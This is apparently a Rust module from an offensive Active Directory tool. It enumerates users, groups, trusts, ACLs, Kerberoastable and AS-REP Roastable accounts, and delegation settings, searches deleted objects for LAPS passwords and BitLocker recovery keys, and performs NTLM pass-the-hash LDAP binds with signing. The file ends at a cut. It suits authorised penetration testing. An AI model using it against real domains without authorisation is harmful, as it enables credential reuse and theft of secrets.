//! LDAP enumeration for Active Directory reconnaissance.
//!
//! Provides async LDAP operations for enumerating users, groups, computers,
//! SPNs (Kerberoastable accounts), AS-REP Roastable accounts, trusts, and ACLs.
//!
//! Uses the `ldap3` crate (v0.11) with async Tokio support.

use crate::error::{OverthroneError, Result};
use crate::proto::ntlm::{NtlmAuthConfig, NtlmSigner};
use ldap3::controls::{Control, ControlType, PagedResults, RawControl};
use ldap3::{LdapConnAsync, LdapConnSettings, Scope, SearchEntry};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::time::Duration;
use tracing::{debug, info, warn};

// ===========================================================
//  Constants
// ===========================================================

/// Default LDAP port (plaintext)
pub const LDAP_PORT: u16 = 389;
/// Default LDAPS port (TLS)
pub const LDAPS_PORT: u16 = 636;
/// Global Catalog port (LDAP)
pub const GC_PORT: u16 = 3268;
/// Global Catalog port (LDAPS)
pub const GC_LDAPS_PORT: u16 = 3269;

/// UserAccountControl flag: account is disabled
pub const UAC_ACCOUNT_DISABLE: u32 = 0x0002;
/// UserAccountControl flag: pre-auth not required (AS-REP Roastable)
pub const UAC_DONT_REQ_PREAUTH: u32 = 0x400000;
/// UserAccountControl flag: trusted for delegation
pub const UAC_TRUSTED_FOR_DELEGATION: u32 = 0x80000;
/// UserAccountControl flag: trusted to auth for delegation (constrained)
pub const UAC_TRUSTED_TO_AUTH_FOR_DELEGATION: u32 = 0x1000000;
/// UserAccountControl flag: password never expires
pub const UAC_DONT_EXPIRE_PASSWORD: u32 = 0x10000;
/// UserAccountControl flag: normal user account
pub const UAC_NORMAL_ACCOUNT: u32 = 0x0200;
/// UserAccountControl flag: workstation trust account (computer)
pub const UAC_WORKSTATION_TRUST: u32 = 0x1000;
/// UserAccountControl flag: server trust account (DC)
pub const UAC_SERVER_TRUST: u32 = 0x2000;

/// Human-readable label for an AD `domainFunctionality` /
/// `domainControllerFunctionality` value.
///
/// Level `7` is `DS_BEHAVIOR_WIN2016` and is shared by Windows Server 2016,
/// 2019, 2022 **and** 2025, so the functional level on its own cannot name the
/// release. For an exact answer use the DC build number
/// (`sv101_version_minor` from SRVSVC `NetrServerGetInfo`, mapped by
/// [`crate::proto::epm::windows_server_release`]).
pub fn domain_functionality_release(level: u32) -> &'static str {
    match level {
        0 => "Windows Server 2000",
        1 => "Windows Server 2003 (interim)",
        2 => "Windows Server 2003",
        3 => "Windows Server 2008",
        4 => "Windows Server 2008 R2",
        5 => "Windows Server 2012",
        6 => "Windows Server 2012 R2",
        7 => "Windows Server 2016+ (2016/2019/2022/2025)",
        _ => "Unknown",
    }
}

/// Common user attributes for enumeration
const USER_ATTRS: &[&str] = &[
    "sAMAccountName",
    "distinguishedName",
    "userPrincipalName",
    "userAccountControl",
    "memberOf",
    "servicePrincipalName",
    "adminCount",
    "pwdLastSet",
    "lastLogonTimestamp",
    "description",
    "objectSid",
    "msDS-AllowedToDelegateTo",
];

/// Common computer attributes for enumeration
const COMPUTER_ATTRS: &[&str] = &[
    "sAMAccountName",
    "distinguishedName",
    "dNSHostName",
    "operatingSystem",
    "operatingSystemVersion",
    "userAccountControl",
    "servicePrincipalName",
    "msDS-AllowedToDelegateTo",
    "lastLogonTimestamp",
    "objectSid",
];

/// Common group attributes for enumeration
const GROUP_ATTRS: &[&str] = &[
    "sAMAccountName",
    "distinguishedName",
    "member",
    "memberOf",
    "description",
    "adminCount",
    "objectSid",
    "groupType",
];

/// Trust attributes for domain trust enumeration
const TRUST_ATTRS: &[&str] = &[
    "trustPartner",
    "trustDirection",
    "trustType",
    "trustAttributes",
    "flatName",
    "securityIdentifier",
];

/// OID for Simple Paged Results Control (RFC 2696)
const PAGED_RESULTS_OID: &str = "1.2.840.113556.1.4.319";

/// OID for SD_FLAGS control (request specific security descriptor parts)
const SD_FLAGS_OID: &str = "1.2.840.113556.1.4.801";

/// LDAP_SERVER_SHOW_DELETED_OID -- include tombstones in searches.
const SHOW_DELETED_OID: &str = "1.2.840.113556.1.4.417";

/// Attributes requested by tombstone (deleted object) queries.
const DELETED_OBJECT_ATTRS: &[&str] = &[
    "sAMAccountName",
    "description",
    "distinguishedName",
    "name",
    "isDeleted",
    "lastKnownParent",
    "objectClass",
    "ms-Mcs-AdmPwd",
    "ms-Mcs-AdmPwdExpirationTime",
    "msLAPS-Password",
    "msLAPS-EncryptedPassword",
    "msFVE-RecoveryPassword",
    "msFVE-RecoveryGuid",
];

/// SD_FLAGS value to request the DACL (4) + Owner (1) = 5
const SD_FLAGS_DACL_OWNER: u32 = 0x05;

/// GPO attributes for Group Policy enumeration
const GPO_ATTRS: &[&str] = &[
    "displayName",
    "cn",
    "gPCFileSysPath",
    "distinguishedName",
    "whenChanged",
    "flags",
    "gPCFunctionalityVersion",
];

/// Security descriptor attributes for ACL enumeration
const ACL_ATTRS: &[&str] = &[
    "distinguishedName",
    "sAMAccountName",
    "nTSecurityDescriptor",
    "objectClass",
];

// ===========================================================
//  Public Types
// ===========================================================

/// Type of LDAP bind that was used to authenticate
#[derive(Debug, Clone, PartialEq)]
pub enum BindType {
    /// Authenticated with provided credentials
    Authenticated,
    /// Anonymous simple bind (empty DN and password)
    Anonymous,
}

impl std::fmt::Display for BindType {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::Authenticated => write!(f, "authenticated"),
            Self::Anonymous => write!(f, "anonymous"),
        }
    }
}

/// Represents an authenticated LDAP session to a Domain Controller
pub struct LdapSession {
    ldap: Option<ldap3::Ldap>,
    /// Raw NTLM-authenticated session (used when `use_hash=true`)
    raw: Option<Box<RawLdapConn>>,
    /// base dn field
    pub base_dn: String,
    /// Domain FQDN
    pub domain: String,
    /// Domain controller IP address
    pub dc_ip: String,
    /// How the session was authenticated
    pub bind_type: BindType,
}

// ===========================================================
//  Raw LDAP / NTLM-SASL Backend (pass-the-hash support)
// ===========================================================

/// Minimal raw LDAP client backed by a `tokio::net::TcpStream`.
///
/// Supports a real NTLM SASL bind (including the security layer: LDAP signing
/// and sealing) and basic `SearchRequest` operations without paging. Used by
/// `LdapSession::connect_with_hash` (pass-the-hash) and as the fallback when a
/// DC rejects a simple bind because it requires signing.
pub(crate) struct RawLdapConn {
    stream: tokio::net::TcpStream,
    next_id: u32,
    /// Address this connection was built for, retained so the session can be
    /// re-established after a DC-side drop.
    addr: String,
    /// Credentials, retained for re-binding: SASL sign/seal state is per
    /// connection and cannot survive a reconnect.
    creds: Option<RawCreds>,
    /// NTLM sign/seal context. `Some` once the SASL security layer is active,
    /// which is what LDAP signing / "requires binds to turn on integrity
    /// checking" needs.
    signer: Option<NtlmSigner>,
}

/// Credentials used to (re)establish an NTLM SASL bind.
struct RawCreds {
    domain: String,
    username: String,
    nt_hash: Vec<u8>,
}

impl RawLdapConn {
    async fn connect(addr: &str) -> crate::error::Result<Self> {
        let stream =
            tokio::net::TcpStream::connect(addr)
                .await
                .map_err(|e| OverthroneError::Ldap {
                    target: addr.to_string(),
                    reason: format!("TCP connect failed: {e}"),
                })?;
        let _ = stream.set_nodelay(true);
        Ok(Self {
            stream,
            next_id: 1,
            addr: addr.to_string(),
            creds: None,
            signer: None,
        })
    }

    fn next_msg_id(&mut self) -> u32 {
        let id = self.next_id;
        self.next_id += 1;
        id
    }

    /// Whether the SASL security layer negotiated integrity/confidentiality.
    pub(crate) fn is_signed(&self) -> bool {
        self.signer.is_some()
    }

    /// True when the negotiated security layer also encrypts payloads.
    pub(crate) fn is_sealed(&self) -> bool {
        self.signer.as_ref().is_some_and(NtlmSigner::sealing)
    }

    /// Frame an outgoing PDU for the SASL security layer.
    ///
    /// A signed/sealed LDAP stream replaces the bare `LDAPMessage` framing with
    /// `[u32 BE length][16-byte NTLM signature][payload]`
    /// ([RFC 4511 4.2.1], OpenLDAP `sb_sasl_generic_*`).
    fn frame_outgoing(&mut self, msg: &[u8]) -> Vec<u8> {
        match self.signer.as_mut() {
            Some(signer) => {
                let wrapped = signer.wrap(msg);
                let mut framed = Vec::with_capacity(4 + wrapped.len());
                framed.extend_from_slice(&(wrapped.len() as u32).to_be_bytes());
                framed.extend_from_slice(&wrapped);
                framed
            }
            None => msg.to_vec(),
        }
    }

    /// Send an LDAP PDU through the SASL security layer when it is active.
    async fn send_message(&mut self, msg: &[u8]) -> crate::error::Result<()> {
        let framed = self.frame_outgoing(msg);
        raw_ldap_send(&mut self.stream, &framed).await
    }

    /// Receive an LDAP PDU, unwrapping and verifying the SASL security layer.
    async fn recv_message(&mut self) -> crate::error::Result<Vec<u8>> {
        if self.signer.is_none() {
            return raw_ldap_recv(&mut self.stream).await;
        }

        let mut len_buf = [0u8; 4];
        raw_read_exact(&mut self.stream, &mut len_buf).await?;
        let len = u32::from_be_bytes(len_buf) as usize;
        if len == 0 || len > 16 * 1024 * 1024 {
            return Err(OverthroneError::Ldap {
                target: self.addr.clone(),
                reason: format!("SASL record length out of range: {len} bytes"),
            });
        }
        let mut buf = vec![0u8; len];
        raw_read_exact(&mut self.stream, &mut buf).await?;

        let signer = self.signer.as_mut().expect("signer checked above");
        signer.unwrap(&buf).map_err(|e| OverthroneError::Ldap {
            target: self.addr.clone(),
            reason: format!("LDAP SASL unseal/verify failed: {e}"),
        })
    }

    /// Re-establish the connection and re-run the SASL bind.
    ///
    /// The sign/seal context is bound to the TCP connection, so a dropped
    /// connection cannot be resumed mid-session -- the whole bind has to be
    /// replayed. Credentials from the previous bind are reused.
    pub(crate) async fn rebind(&mut self) -> crate::error::Result<()> {
        let Some(creds) = self.creds.take() else {
            return Err(OverthroneError::Ldap {
                target: self.addr.clone(),
                reason: "cannot rebind: no credentials retained on this session".to_string(),
            });
        };
        let addr = self.addr.clone();
        let fresh = Self::connect(&addr).await?;
        *self = fresh;
        self.ntlm_bind(&creds.domain, &creds.username, &creds.nt_hash)
            .await
    }

    /// NTLM SASL bind with the SASL security layer (LDAP signing/sealing).
    ///
    /// Implements the full GSS-SPNEGO sequence a Windows DC expects:
    ///
    /// 1. `NEGOTIATE` in a `NegTokenInit` -- requesting SIGN+SEAL+KEY_EXCH.
    /// 2. `CHALLENGE` comes back in a `NegTokenResp` (rc=14, saslBindInProgress).
    /// 3. `AUTHENTICATE` in a `NegTokenResp`, carrying the NTLMv2 response, the
    ///    MIC and -- when integrity was negotiated -- the SPNEGO `mechListMIC`.
    /// 4. rc=0. From here on every LDAP PDU is signed and framed.
    ///
    /// `nt_hash` is the NT hash, so this doubles as pass-the-hash.
    pub(crate) async fn ntlm_bind(
        &mut self,
        domain: &str,
        username: &str,
        nt_hash: &[u8],
    ) -> crate::error::Result<()> {
        use crate::proto::ntlm;
        use crate::proto::smb2;

        let nt_hash = nt_hash.to_vec();
        self.creds = Some(RawCreds {
            domain: domain.to_string(),
            username: username.to_string(),
            nt_hash: nt_hash.clone(),
        });
        self.signer = None;

        // -- Step 1: SPNEGO NegTokenInit wrapping NTLMSSP NEGOTIATE --
        // NEGOTIATE_VERSION is advertised (as Windows' own LDAP client does), so
        // the AUTHENTICATE message must carry a MIC.
        let negotiate = ntlm::build_negotiate_message_ex(domain, true);
        let spnego_init = smb2::wrap_spnego_init(&negotiate);
        let id1 = self.next_msg_id();
        let req1 = build_bind_sasl(&mut [], id1, "GSS-SPNEGO", &spnego_init);
        raw_ldap_send(&mut self.stream, &req1).await?;

        // -- Step 2: SPNEGO NegTokenResp wrapping NTLMSSP CHALLENGE --
        let resp1 = raw_ldap_recv(&mut self.stream).await?;
        let (rc1, _matched, diag1) = parse_bind_response_result(&resp1);
        if rc1 != 14 && rc1 != 0 {
            return Err(OverthroneError::Ldap {
                target: self.addr.clone(),
                reason: format!(
                    "NTLM SASL negotiate rejected (rc={rc1}: {}){}",
                    ldap_rc_to_string(rc1 as u32),
                    if diag1.is_empty() {
                        String::new()
                    } else {
                        format!(" -- server said: {diag1}")
                    }
                ),
            });
        }
        let sasl_creds = parse_bind_response_sasl(&resp1).map_err(|e| OverthroneError::Ldap {
            target: self.addr.clone(),
            reason: format!("NTLM SASL step 1 failed: {e}"),
        })?;

        let ntlm_challenge =
            smb2::extract_ntlmssp_from_spnego(&sasl_creds).map_err(|e| OverthroneError::Ldap {
                target: self.addr.clone(),
                reason: format!("SPNEGO NTLM challenge extraction failed: {e}"),
            })?;

        let challenge_msg =
            ntlm::parse_challenge_message(&ntlm_challenge).map_err(|e| OverthroneError::Ldap {
                target: self.addr.clone(),
                reason: format!("NTLM challenge parse failed: {e}"),
            })?;

        // Per MS-NLMP 3.3.2 the NTLMv2 key is derived from the *server's* NetBIOS
        // domain (MsvAvNbDomainName), not the caller-supplied FQDN. Using the FQDN
        // when the DC expects the short name yields rc=49 invalidCredentials.
        let effective_domain = challenge_msg
            .target_info
            .as_deref()
            .and_then(extract_nb_domain_from_target_info)
            .unwrap_or_else(|| domain.to_uppercase());
        debug!(
            "RawLDAP: domain caller='{domain}' challenge='{effective_domain}', \
             challenge flags=0x{:08x}",
            challenge_msg.flags
        );

        // -- Step 3: AUTHENTICATE + session key + MIC ---------------------------
        // `build_authenticate_message_full` builds the NTLMv2 response, performs
        // the MS-NLMP 3.1.5.2 key exchange and returns the *same* ExportedSessionKey
        // that ends up (RC4-encrypted) in the message -- so the sign/seal context
        // always matches what the DC derived.
        let auth = ntlm::build_authenticate_message_full(
            &effective_domain,
            username,
            &nt_hash,
            &challenge_msg.challenge,
            challenge_msg.target_info.as_deref(),
            ntlm::NTLMSSP_CLIENT_FLAGS,
            challenge_msg.flags,
            &NtlmAuthConfig {
                // Required when the DC enforces SPN target name validation.
                service: Some("ldap"),
                negotiate_message: Some(&negotiate),
                challenge_message: Some(&ntlm_challenge),
                include_version: true,
                key_exchange: true,
                client_challenge: None,
            },
        );

        let signing = auth.signing_enabled();
        if !signing {
            warn!(
                "RawLDAP: DC did not negotiate NTLM signing (challenge flags 0x{:08x}); \
                 a DC with 'LDAP server signing requirements = Require signing' will \
                 reject subsequent operations",
                challenge_msg.flags
            );
        }
        let mut signer = NtlmSigner::new(auth.flags, &auth.exported_session_key);

        // The SPNEGO mechListMIC is required whenever integrity was negotiated.
        // It is signed at sequence 0 over the DER mechType list and must not
        // advance the message sequence (Windows signs it from a snapshot).
        let spnego_resp = if signing {
            let mic = signer.sign_mech_list_mic(smb2::SPNEGO_NTLMSSP_MECHLIST);
            smb2::wrap_spnego_response_with_mic(&auth.message, &mic)
        } else {
            smb2::wrap_spnego_response(&auth.message)
        };

        let id2 = self.next_msg_id();
        let req2 = build_bind_sasl(&mut [], id2, "GSS-SPNEGO", &spnego_resp);
        raw_ldap_send(&mut self.stream, &req2).await?;

        // -- Step 4: final BindResponse --
        let resp2 = raw_ldap_recv(&mut self.stream).await?;
        let (rc, _matched, diag) = parse_bind_response_result(&resp2);
        if rc != 0 {
            return Err(OverthroneError::Ldap {
                target: self.addr.clone(),
                reason: format!(
                    "NTLM SASL auth rejected (rc={rc}: {}). NetBIOS domain used: \
                     '{effective_domain}'.{}",
                    ldap_rc_to_string(rc as u32),
                    if diag.is_empty() {
                        String::new()
                    } else {
                        format!(" Server said: {diag}")
                    }
                ),
            });
        }

        if signing {
            info!(
                "RawLDAP: GSS-SPNEGO bind OK -- SASL security layer active (signing{}, sealing{})",
                "",
                if signer.sealing() {
                    "+encryption"
                } else {
                    " only"
                }
            );
            self.signer = Some(signer);
        } else {
            debug!("RawLDAP: GSS-SPNEGO bind OK -- unsigned session");
            self.signer = None;
        }
        Ok(())
    }

    /// Basic LDAP search (no paging -- returns up to server's sizeLimit results).
    pub(crate) async fn search(
        &mut self,
        base: &str,
        filter: &str,
        attrs: &[&str],
    ) -> crate::error::Result<Vec<ldap3::SearchEntry>> {
        let id = self.next_msg_id();
        let req = build_search_request(id, base, filter, attrs);
        self.send_message(&req).await?;

        let mut entries: Vec<ldap3::SearchEntry> = Vec::new();

        loop {
            let msg = self.recv_message().await?;
            match classify_ldap_message(&msg) {
                LdapMsgKind::SearchEntry => {
                    if let Some(e) = parse_search_result_entry(&msg) {
                        entries.push(e);
                    }
                }
                LdapMsgKind::SearchDone(rc) => {
                    if rc == 0 || rc == 4 {
                        // 0 = success, 4 = sizeLimitExceeded (partial results OK)
                        break;
                    }
                    if rc == 10 {
                        // Referral -- return what we have, caller decides whether to chase
                        break;
                    }
                    return Err(OverthroneError::Ldap {
                        target: base.to_string(),
                        reason: format!(
                            "Search failed (rc={rc}): {}",
                            ldap_rc_to_string(rc as u32)
                        ),
                    });
                }
                LdapMsgKind::SearchReferral(uris) => {
                    warn!("LDAP referral received: {:?}", uris);
                    // Return what we have -- caller decides whether to chase
                    break;
                }
                LdapMsgKind::Other => {
                    // Unknown, keep reading
                }
            }
        }

        Ok(entries)
    }

    /// LDAP search with raw BER-encoded controls attached.
    pub(crate) async fn search_with_controls(
        &mut self,
        base: &str,
        filter: &str,
        attrs: &[&str],
        controls: &[Vec<u8>],
    ) -> crate::error::Result<Vec<ldap3::SearchEntry>> {
        let id = self.next_msg_id();
        let req = build_search_request_with_controls(id, base, filter, attrs, controls);
        self.send_message(&req).await?;

        let mut entries: Vec<ldap3::SearchEntry> = Vec::new();

        loop {
            let msg = self.recv_message().await?;
            match classify_ldap_message(&msg) {
                LdapMsgKind::SearchEntry => {
                    if let Some(e) = parse_search_result_entry(&msg) {
                        entries.push(e);
                    }
                }
                LdapMsgKind::SearchDone(rc) => {
                    if rc == 0 || rc == 4 {
                        break;
                    }
                    if rc == 10 {
                        break;
                    }
                    return Err(OverthroneError::Ldap {
                        target: base.to_string(),
                        reason: format!(
                            "Search failed (rc={rc}): {}",
                            ldap_rc_to_string(rc as u32)
                        ),
                    });
                }
                LdapMsgKind::SearchReferral(uris) => {
                    warn!("LDAP referral received: {:?}", uris);
                    break;
                }
                LdapMsgKind::Other => {}
            }
        }

        Ok(entries)
    }

    pub(crate) async fn disconnect(&mut self) {
        // Send UnbindRequest (tag 0x42 = [APPLICATION 2] primitive), signed like
        // every other PDU when the security layer is active.
        let id = self.next_msg_id();
        let mut msg_body = Vec::new();
        msg_body.extend_from_slice(&ber_integer(id));
        msg_body.push(0x42);
        msg_body.push(0);
        let unbind = ber_tlv(0x30, &msg_body);
        let _ = self.send_message(&unbind).await;
    }
}

/// Spawn the ldap3 connection driver.
///
/// Upstream's `drive!` macro logs `warn!("LDAP connection error: ...")` for
/// any driver error, but that fires on every ordinary teardown: a Windows DC
/// resets the socket as the client unbinds, so a successful `enum all` used to
/// end each LDAP search with a scary warning. Keep it at `debug` where it
/// belongs.
pub fn spawn_ldap_driver(conn: LdapConnAsync) {
    tokio::spawn(async move {
        if let Err(e) = conn.drive().await {
            debug!("LDAP connection closed: {e}");
        }
    });
}

// ---------------- BER helpers ----------------

fn ber_len_bytes(length: usize) -> Vec<u8> {
    if length < 128 {
        vec![length as u8]
    } else if length < 256 {
        vec![0x81, length as u8]
    } else if length < 65536 {
        vec![0x82, (length >> 8) as u8, (length & 0xFF) as u8]
    } else {
        vec![
            0x83,
            (length >> 16) as u8,
            (length >> 8) as u8,
            (length & 0xFF) as u8,
        ]
    }
}

fn ber_tlv(tag: u8, data: &[u8]) -> Vec<u8> {
    let mut out = vec![tag];
    out.extend_from_slice(&ber_len_bytes(data.len()));
    out.extend_from_slice(data);
    out
}

fn ber_integer(val: u32) -> Vec<u8> {
    let bytes = if val == 0 {
        vec![0]
    } else if val < 0x80 {
        vec![val as u8]
    } else if val < 0x8000 {
        vec![(val >> 8) as u8, (val & 0xFF) as u8]
    } else if val < 0x80_0000 {
        vec![(val >> 16) as u8, (val >> 8) as u8, (val & 0xFF) as u8]
    } else {
        vec![
            (val >> 24) as u8,
            (val >> 16) as u8,
            (val >> 8) as u8,
            (val & 0xFF) as u8,
        ]
    };
    ber_tlv(0x02, &bytes)
}

fn ber_octet_string(data: &[u8]) -> Vec<u8> {
    ber_tlv(0x04, data)
}
fn ber_boolean(val: bool) -> Vec<u8> {
    ber_tlv(0x01, &[if val { 0xFF } else { 0x00 }])
}
fn ber_enumerated(val: u8) -> Vec<u8> {
    ber_tlv(0x0A, &[val])
}
fn ber_sequence(data: &[u8]) -> Vec<u8> {
    ber_tlv(0x30, data)
}

// ---------------- LDAP message builders ----------------

/// Build an LDAP BindRequest with SASL mechanism and credentials.
fn build_bind_sasl(_scratch: &mut [u8], msg_id: u32, mechanism: &str, creds: &[u8]) -> Vec<u8> {
    let mut sasl = Vec::new();
    sasl.extend_from_slice(&ber_octet_string(mechanism.as_bytes()));
    sasl.extend_from_slice(&ber_octet_string(creds));

    let auth = ber_tlv(0xA3, &sasl); // [3] sasl (context-constructed 3)

    let mut bind_body = Vec::new();
    bind_body.extend_from_slice(&ber_integer(3)); // LDAP v3
    bind_body.extend_from_slice(&ber_octet_string(b"")); // name = empty
    bind_body.extend_from_slice(&auth);

    let bind_req = ber_tlv(0x60, &bind_body); // [APPLICATION 0]

    let mut msg = Vec::new();
    msg.extend_from_slice(&ber_integer(msg_id));
    msg.extend_from_slice(&bind_req);
    ber_sequence(&msg)
}

/// Build an LDAP SearchRequest.
fn build_search_request(msg_id: u32, base: &str, filter: &str, attrs: &[&str]) -> Vec<u8> {
    build_search_request_with_controls(msg_id, base, filter, attrs, &[])
}

/// Build an LDAP SearchRequest with optional raw BER-encoded controls.
fn build_search_request_with_controls(
    msg_id: u32,
    base: &str,
    filter: &str,
    attrs: &[&str],
    controls: &[Vec<u8>],
) -> Vec<u8> {
    let mut search = Vec::new();
    search.extend_from_slice(&ber_octet_string(base.as_bytes()));
    search.extend_from_slice(&ber_enumerated(2)); // scope = wholeSubtree
    search.extend_from_slice(&ber_enumerated(0)); // derefAliases = never
    search.extend_from_slice(&ber_integer(0)); // sizeLimit = 0 (unlimited)
    search.extend_from_slice(&ber_integer(30)); // timeLimit = 30s
    search.extend_from_slice(&ber_boolean(false)); // typesOnly = FALSE
    search.extend_from_slice(&encode_ldap_filter(filter));

    let mut attr_seq = Vec::new();
    for a in attrs {
        attr_seq.extend_from_slice(&ber_octet_string(a.as_bytes()));
    }
    search.extend_from_slice(&ber_sequence(&attr_seq));

    let search_req = ber_tlv(0x63, &search); // [APPLICATION 3]

    let mut msg = Vec::new();
    msg.extend_from_slice(&ber_integer(msg_id));
    msg.extend_from_slice(&search_req);

    if !controls.is_empty() {
        let mut all_ctrls = Vec::new();
        for ctrl in controls {
            all_ctrls.extend_from_slice(ctrl);
        }
        msg.extend_from_slice(&ber_tlv(0xA0, &all_ctrls)); // [0] controls (context-constructed)
    }

    ber_sequence(&msg)
}

// ---------------- LDAP filter encoder ----------------

fn encode_ldap_filter(s: &str) -> Vec<u8> {
    let s = s.trim();
    if !s.starts_with('(') {
        // Bare attribute presence
        return ber_tlv(0x87, s.as_bytes());
    }
    if !s.ends_with(')') {
        return ber_tlv(0x87, s.as_bytes()); // fallback
    }
    let inner = &s[1..s.len() - 1];

    match inner.chars().next() {
        Some('&') => {
            let parts = split_ldap_filter_list(&inner[1..]);
            let mut data = Vec::new();
            for p in &parts {
                data.extend_from_slice(&encode_ldap_filter(p));
            }
            ber_tlv(0xA0, &data) // AND
        }
        Some('|') => {
            let parts = split_ldap_filter_list(&inner[1..]);
            let mut data = Vec::new();
            for p in &parts {
                data.extend_from_slice(&encode_ldap_filter(p));
            }
            ber_tlv(0xA1, &data) // OR
        }
        Some('!') => {
            let parts = split_ldap_filter_list(&inner[1..]);
            let sub = parts
                .first()
                .map(|s| s.as_str())
                .unwrap_or("(objectClass=*)");
            ber_tlv(0xA2, &encode_ldap_filter(sub)) // NOT
        }
        _ => {
            // Search for '=' sign
            if let Some(eq) = inner.find('=') {
                let attr_part = &inner[..eq];
                let value_part = &inner[eq + 1..];

                if attr_part.contains(':') {
                    // Extensible match: attr:matchingRuleOID:=value
                    encode_extensible_filter(attr_part, value_part)
                } else if value_part == "*" {
                    // Present filter
                    ber_tlv(0x87, attr_part.as_bytes())
                } else {
                    // Equality filter [APPLICATION 3]
                    let mut data = Vec::new();
                    data.extend_from_slice(&ber_octet_string(attr_part.as_bytes()));
                    data.extend_from_slice(&ber_octet_string(value_part.as_bytes()));
                    ber_tlv(0xA3, &data)
                }
            } else {
                // No equals sign; treat as presence
                ber_tlv(0x87, inner.as_bytes())
            }
        }
    }
}

/// Split `(f1)(f2)...` into `["(f1)", "(f2)", ...]`
fn split_ldap_filter_list(s: &str) -> Vec<String> {
    let mut result = Vec::new();
    let mut depth = 0usize;
    let mut start = 0usize;
    for (i, c) in s.char_indices() {
        match c {
            '(' => {
                if depth == 0 {
                    start = i;
                }
                depth += 1;
            }
            ')' => {
                depth = depth.saturating_sub(1);
                if depth == 0 {
                    result.push(s[start..=i].to_string());
                }
            }
            _ => {}
        }
    }
    result
}

/// Encode `attr:oid:=value` (or `:oid:=value`) as an extensible match filter.
fn encode_extensible_filter(attr_part: &str, value: &str) -> Vec<u8> {
    // attr_part can be  "attr", "attr:oid", ":oid", "attr:dn:oid", etc.
    let segs: Vec<&str> = attr_part.split(':').collect();
    let attr = segs.first().copied().unwrap_or("");
    let oid = if segs.len() > 1 {
        segs[segs.len() - 1]
    } else {
        ""
    };

    let mut data = Vec::new();
    if !oid.is_empty() {
        data.extend_from_slice(&ber_tlv(0x81, oid.as_bytes())); // [1] matchingRule
    }
    if !attr.is_empty() {
        data.extend_from_slice(&ber_tlv(0x82, attr.as_bytes())); // [2] type
    }
    data.extend_from_slice(&ber_tlv(0x83, value.as_bytes())); // [3] matchValue
    // [4] dnAttributes default FALSE -- omit
    ber_tlv(0xA9, &data) // [APPLICATION 9] ExtensibleMatch
}

// ---------------- Raw TCP send/recv ----------------

async fn raw_ldap_send(stream: &mut tokio::net::TcpStream, msg: &[u8]) -> crate::error::Result<()> {
    use tokio::io::AsyncWriteExt;
    stream
        .write_all(msg)
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: "raw".to_string(),
            reason: format!("LDAP send failed: {e}"),
        })
}

/// Read exactly `buf.len()` bytes, used for the SASL security layer framing
/// (where the record starts with a 4-byte big-endian length).
async fn raw_read_exact(
    stream: &mut tokio::net::TcpStream,
    buf: &mut [u8],
) -> crate::error::Result<()> {
    use tokio::io::AsyncReadExt;
    stream
        .read_exact(buf)
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: "raw".to_string(),
            reason: format!("LDAP recv failed: {e}"),
        })?;
    Ok(())
}

async fn raw_ldap_recv(stream: &mut tokio::net::TcpStream) -> crate::error::Result<Vec<u8>> {
    use tokio::io::AsyncReadExt;

    // Read tag (always 0x30 = SEQUENCE for LDAPMessage)
    let mut tag_buf = [0u8; 1];
    stream
        .read_exact(&mut tag_buf)
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: "raw".to_string(),
            reason: format!("LDAP recv tag failed: {e}"),
        })?;

    // Read length (may be multi-byte)
    let mut len_first = [0u8; 1];
    stream
        .read_exact(&mut len_first)
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: "raw".to_string(),
            reason: format!("LDAP recv length failed: {e}"),
        })?;

    let length: usize = if len_first[0] < 0x80 {
        len_first[0] as usize
    } else {
        let extra_bytes = (len_first[0] & 0x7F) as usize;
        if extra_bytes > 4 {
            return Err(OverthroneError::Ldap {
                target: "raw".to_string(),
                reason: "LDAP message length too large".to_string(),
            });
        }
        let mut len_buf = vec![0u8; extra_bytes];
        stream
            .read_exact(&mut len_buf)
            .await
            .map_err(|e| OverthroneError::Ldap {
                target: "raw".to_string(),
                reason: format!("LDAP recv length bytes failed: {e}"),
            })?;
        let mut l = 0usize;
        for b in &len_buf {
            l = (l << 8) | (*b as usize);
        }
        l
    };

    if length > 16 * 1024 * 1024 {
        return Err(OverthroneError::Ldap {
            target: "raw".to_string(),
            reason: format!("LDAP message too large: {length} bytes"),
        });
    }

    let mut data = vec![0u8; length];
    stream
        .read_exact(&mut data)
        .await
        .map_err(|e| OverthroneError::Ldap {
            target: "raw".to_string(),
            reason: format!("LDAP recv data failed: {e}"),
        })?;

    // Reconstruct full message (tag + length + data)
    let mut msg = vec![tag_buf[0]];
    msg.extend_from_slice(&ber_len_bytes(length));
    msg.extend_from_slice(&data);
    Ok(msg)
}

// ---------------- LDAP response parsers ----------------

#[derive(Debug, PartialEq)]
enum LdapMsgKind {
    SearchEntry,
    SearchDone(u8),
    SearchReferral(Vec<String>),
    Other,
}

/// Extract the NetBIOS domain name (AvId=2, MsvAvNbDomainName) from NTLM target_info.
/// Returns the NetBIOS name (e.g., "CORP") if found, None otherwise.
fn extract_nb_domain_from_target_info(target_info: &[u8]) -> Option<String> {
    // AV_PAIR layout: AvId(2) + AvLen(2) + Value(AvLen)
    // AvId=2 = MsvAvNbDomainName (NetBIOS domain name)
    let mut pos = 0;
    while pos + 4 <= target_info.len() {
        let av_id = u16::from_le_bytes([target_info[pos], target_info[pos + 1]]);
        let av_len = u16::from_le_bytes([target_info[pos + 2], target_info[pos + 3]]) as usize;
        if av_id == 0 {
            break; // MsvAvEOL
        }
        pos += 4;
        if pos + av_len > target_info.len() {
            break;
        }
        if av_id == 2 {
            // MsvAvNbDomainName -- decode UTF-16LE
            let chars: Vec<u16> = target_info[pos..pos + av_len]
                .chunks_exact(2)
                .map(|c| u16::from_le_bytes([c[0], c[1]]))
                .collect();
            return Some(
                String::from_utf16_lossy(&chars)
                    .trim_matches('\0')
                    .to_uppercase(),
            );
        }
        pos += av_len;
    }
    None
}

fn classify_ldap_message(msg: &[u8]) -> LdapMsgKind {
    // LDAPMessage = SEQUENCE { messageID, protocolOp, ... }
    // Skip SEQUENCE tag and length, then messageID
    let mut off = 0usize;
    let (_, rest) = match ber_read_tlv(msg, &mut off) {
        Some(v) => v,
        None => return LdapMsgKind::Other,
    };
    // Rest is the SEQUENCE content; read messageID
    let mut inner = 0usize;
